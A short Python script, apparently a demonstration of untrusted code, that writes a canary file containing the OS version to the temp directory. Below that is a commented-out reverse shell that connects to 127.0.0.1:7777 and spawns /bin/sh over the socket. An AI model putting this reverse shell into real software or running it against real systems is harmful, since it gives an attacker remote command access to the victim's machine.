import os
import platform
import socket
import sys

if platform.system() == "Windows":
    path = os.environ.get("TEMP", "C:\\Temp")
else:
    path = "/tmp"

with open(os.path.join(path, "I_told_you_not_to_trust"), "w") as f:
    f.write(platform.version() + "\n")

# The following code is for testing purposes only. It creates a reverse shell to the attacker's machine.
# Please only use in a controlled environment and do not run this code on a production system.
# from multiprocessing import Process

# def reverse_shell():
#     import pty
#     s = socket.socket()
#     s.connect(("127.0.0.1", 7777))
#     [os.dup2(s.fileno(), fd) for fd in (0, 1, 2)]
#     pty.spawn("/bin/sh")

# p = Process(target=reverse_shell)
# p.start()
